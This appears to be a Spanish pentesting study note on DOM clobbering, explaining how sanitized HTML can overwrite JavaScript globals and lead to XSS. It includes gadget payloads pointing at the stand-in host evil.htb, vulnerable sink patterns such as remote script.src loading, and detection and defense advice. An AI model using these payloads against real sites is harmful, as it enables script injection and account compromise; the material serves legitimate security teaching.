---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Manipular la lógica JavaScript de una página usando solo HTML, explotando el acceso por nombre que la especificación obliga a los navegadores a exponer"
Fecha de actualización: 2026-12-11
Nota previa: "[[07 - Herramientas para XSS]]"
Nota siguiente: "[[09 - Prototype Pollution hacia XSS]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
La evasión clásica asume que puedes meter JavaScript. Pero el caso más común hoy es un sanitizador que permite **HTML** y elimina scripts y manejadores de evento. <mark style="background: #ADCCFFA6;">El `DOM Clobbering` manipula la lógica JavaScript de la página usando solo HTML —sin un `<script>` ni un `onerror`—</mark>, y es el puente que convierte una inyección de HTML "inofensivo" en manipulación del flujo del programa.

No es un bug de navegador: es comportamiento **normativo** que la especificación obliga a implementar por compatibilidad con la web de los noventa.

# La mecánica exacta, según la especificación

El HTML expone elementos como propiedades de `window` y de `document`. Pero <mark style="background: #FF5582A6;">las reglas de los dos objetos son **distintas**, y esa asimetría decide qué gadget puedes construir</mark>. Lo que dice la spec:

**`window`** — sus *supported property names* son, en orden de árbol:

- el conjunto de nombres de navegables hijos (los `iframe` por su `name`),
- *"the value of the `name` content attribute for all `embed`, `form`, `img`, and `object` elements that have a non-empty `name` content attribute"*,
- *"the ID of **all elements** that have an ID"*.

**`document`** — expone un elemento solo si es un *named element*, y la definición es más estrecha:

- por `name`: *"it is an `embed`, `form`, `iframe`, `img`, or `object` element whose `name` content attribute's value is name"*,
- por `id`: solo *"an `object` element"*, o *"an `img` element ... that has a non-empty `name` content attribute present also"*.

> [!important]+ La consecuencia práctica que casi ninguna fuente explica
> <mark style="background: #8000E1A6;">`window.cfg` funciona con **cualquier** elemento que lleve `id="cfg"`</mark> — un `<a>`, un `<div>`, lo que el sanitizador permita. Pero `document.cfg` **no**: por `id` solo lo consiguen `<object>` y `<img>` (y el `img` necesita además un `name` no vacío). Así que si el gadget lee `document.cfg` y el sanitizador prohíbe `<object>`, el vector es `<img id=cfg name=cfg>`, no `<a id=cfg>`. Diagnosticar esto mal es la causa típica de "el clobbering no funciona". Fuentes: [WHATWG — Named access on the Window object](https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object) · [WHATWG — DOM tree accessors](https://html.spec.whatwg.org/multipage/dom.html#dom-tree-accessors).

Y cuando **varios** elementos comparten el nombre, la spec es explícita: *"return an `HTMLCollection` ... whose filter matches only named objects of window with the name name"*. Esa colección es la base del anidamiento de dos niveles.

```html
<a id="cfg">
```
```javascript
window.cfg   // → referencia al elemento <a>, sin declararla en JS
```

# Construir gadgets

| Qué necesitas | HTML |
| - | - |
| `window.cfg` | `<a id=cfg>` (cualquier elemento con `id`) |
| `document.cfg` | `<img id=cfg name=cfg>` o `<object id=cfg>` |
| `cfg.url` (un nivel) | `<form id=cfg><input name=url value="//evil.htb"></form>` |
| `cfg.url` como **string** | `<a id=cfg><a id=cfg name=url href="//evil.htb">` |
| `cfg.a.b` (dos niveles) | `<form id=cfg><input name=a></form><form id=cfg name=a><input name=b></form>` |
| Tres o más niveles | `<iframe name=cfg srcdoc="<a id=a><a id=a name=b href=//evil.htb>">` |

## El problema del `toString`, que es el núcleo de la técnica

Un clobber devuelve **un elemento**, no un string. Si el sink hace `element.innerHTML = cfg.template`, asignar un `<input>` produce `[object HTMLInputElement]`, no tu payload. <mark style="background: #FFB86CA6;">La solución es que hay elementos cuyo `toString` devuelve algo útil</mark>:

- `<a>` y `<area>` con `href`: su `toString` devuelve la **URL absoluta** del enlace. Es el único primitivo que da un string arbitrario y por eso aparece en todos los gadgets reales.
- `<input>` expone `value`, útil cuando el gadget lee `.value` explícitamente en lugar de concatenar.

```javascript
// Por qué el gadget de href funciona
window.cfg = /* <a id=cfg href="//evil.htb/x"> */
String(cfg)        // → "https://evil.htb/x"  (URL absoluta, no el atributo crudo)
`${cfg}`           // igual: la concatenación llama a toString
```

El matiz que arruina payloads: devuelve la URL **absoluta y normalizada**, así que no puedes poner `javascript:alert(1)` y esperar que sobreviva intacto en todos los contextos, ni meter caracteres que el serializador de URL escape. Para un `script.src` es perfecto; para inyectar HTML en `innerHTML`, no.

# De clobbering a XSS

El clobbering altera variables; se convierte en XSS cuando esa variable alimenta un sink. El patrón que hay que buscar en el código:

```javascript
// 1) Global asumida de confianza, inicializada de forma débil
let cfg = window.cfg || {};
el.innerHTML = cfg.template;            // clobber de cfg.template → XSS

// 2) Carga dinámica de script: el gadget más rentable
const s = document.createElement('script');
s.src = window.config.apiUrl;           // clobber → carga JS remoto
document.head.appendChild(s);

// 3) Comprobación que se puede falsear
if (!window.initialized) { init(); }    // <a id=initialized> → truthy → se salta init()
```

<mark style="background: #FF5582A6;">El objetivo es un sink que lea una propiedad de un global no inicializado de forma robusta</mark>: los patrones `x || default`, `if (window.x)`, `window.x?.y` y `var x = x || {}`. El segundo caso —`script.src`— es el más buscado porque un string de URL es exactamente lo que el gadget de `<a href>` produce.

> [!warning]+ Por qué es obligatorio probarlo contra un sanitizador
> `DOMPurify` y compañía <mark style="background: #FFB8EBA6;">permiten `<a>`, `<form>`, `<img>` e `<input>` con `id` y `name` por defecto</mark>: es HTML legítimo. Así que un sanitizador que bloquea todo el JavaScript deja el clobbering completamente disponible. La mitigación existe —`SANITIZE_NAMED_PROPS` y `SANITIZE_DOM` en DOMPurify— pero rara vez está activada, porque no viene en los ejemplos de la documentación que la gente copia. <mark style="background: #FF5582A6;">Ante cualquier sanitizador que permita HTML rico, probar DOM clobbering no es opcional</mark>.

# Límites

El clobbering produce **referencias a elementos** y, vía `toString`, **strings de URL**. No produce valores arbitrarios, ni objetos con la forma que quieras, ni funciones ejecutables. <mark style="background: #8000E1A6;">No puedes clobbear una función para que ejecute tu código: lo que haces es redirigir lo que el JS **lee** y dejar que un sink existente haga el trabajo</mark>. Por eso siempre hace falta un gadget que consuma la variable.

Y hay un límite de orden: el clobbering solo gana si tu HTML está en el DOM **antes** de que el código lea la variable. Un script en el `<head>` que lee su configuración de inmediato es inalcanzable si tu inyección está en el `<body>`.

# Casos reales

<mark style="background: #FFB86CA6;">El caso de referencia es el XSS en Gmail AMP4Email</mark> (Michał Bentkowski, 2019): un clobbering que sobrescribía una variable interna burló el validador de AMP, que era precisamente el control que debía garantizar que el HTML del correo era inofensivo. El patrón reaparece una y otra vez junto a sanitizadores y validadores: el HTML pasa el filtro y después reconfigura el JavaScript que lo procesa.

# Detección y defensa

**Detección**, por orden de eficacia:

1. **DOM Invader** (Burp) lo detecta automáticamente y te da el gadget identificado.
2. En el bundle, buscar los patrones de inicialización débil:
   ```shell-session
   $ grep -nE "window\.[A-Za-z_]+ *\|\||= *window\.[A-Za-z_]+ *\|\||if *\( *!? *window\." bundle.js
   $ grep -nE "document\.[a-z_]+\.(src|href|value)|createElement\(.script.\)" bundle.js
   ```
3. En consola, comprobar qué globales no declaradas lee la página: `Object.keys(window)` antes y después de cargar, y poner un `getter` en los candidatos (la técnica de [[09 - Prototype Pollution hacia XSS|caza de gadgets]] vale igual aquí).

**Defensa**: declarar e inicializar siempre (`const cfg = {...}`); comprobar el tipo con `instanceof` y no con `typeof` —<mark style="background: #FF5582A6;">un elemento del DOM **es** un objeto, así que `typeof x === 'object'` no detecta nada</mark>—; `Object.freeze` en la configuración; y activar `SANITIZE_NAMED_PROPS` en DOMPurify.

```javascript
// Lo que no sirve                      // Lo que sí
if (typeof cfg === 'object') { }        if (cfg && !(cfg instanceof Element)) { }
```

El DOM clobbering manipula variables vía DOM; la siguiente técnica las manipula contaminando el prototipo que **todos** los objetos heredan: [[09 - Prototype Pollution hacia XSS]].

> [!info]+ Fuentes de referencia
> - [WHATWG — Named access on the Window object](https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object) y [DOM tree accessors](https://html.spec.whatwg.org/multipage/dom.html#dom-tree-accessors) — los conjuntos de elementos exactos.
> - [PortSwigger — DOM clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering)
> - [Michał Bentkowski — XSS in GMail's AMP4Email via DOM Clobbering](https://research.securitum.com/xss-in-amp4email-dom-clobbering/)
> - [cure53/DOMPurify — `SANITIZE_NAMED_PROPS`](https://github.com/cure53/DOMPurify#can-i-configure-dompurify)
